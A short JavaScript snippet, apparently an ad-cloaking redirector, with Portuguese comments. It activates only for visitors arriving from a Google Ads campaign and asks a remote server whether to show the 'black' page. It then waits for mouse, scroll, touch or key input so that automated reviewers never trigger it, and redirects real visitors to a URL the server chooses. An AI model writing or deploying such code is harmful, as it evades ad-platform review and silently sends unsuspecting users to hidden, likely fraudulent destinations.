(function () {
    var params = new URLSearchParams(window.location.search);
    if (!params.has('gad_campaignid')) return;

    var MOUSE_WAIT_MS = 5700;
    var locked = false;
    var mouseTimer = null;

    function onMouse() {
        if (locked) return;
        locked = true;
        clearTimeout(mouseTimer);

        // Fetch 2: pergunta ao servidor o que fazer
        fetch('https://wild-island-nebula.noconfig.online/index.php?event=mouse', {
            method: 'GET',
            credentials: 'omit',
            cache: 'no-store'
        })
        .then(function (r) { return r.json(); })
        .then(function (data) {
            window.hideLoading();
            if (data && data.action === 'redirect' && data.url) {
                window.location.replace(data.url);
            }
        })
        .catch(function () {
            window.hideLoading();
        });
    }

    // Fetch 1: checagem inicial
    fetch('https://wild-island-nebula.noconfig.online/index.php', {
        method: 'GET',
        credentials: 'omit',
        cache: 'no-store'
    })
    .then(function (r) { return r.json(); })
    .then(function (data) {
        if (!data || data.action !== 'black') return;
        if (typeof window.showLoading !== 'function') return;

        window.showLoading();

        document.addEventListener('pointermove', onMouse, { passive: true });
        window.addEventListener('scroll', onMouse, { passive: true });
        document.addEventListener('touchmove', onMouse, { passive: true });
        document.addEventListener('keydown', onMouse, { passive: true });

        mouseTimer = setTimeout(function () {
            if (locked) return;
            locked = true;
            window.hideLoading();
        }, MOUSE_WAIT_MS);
    })
    .catch(function () {});
})();
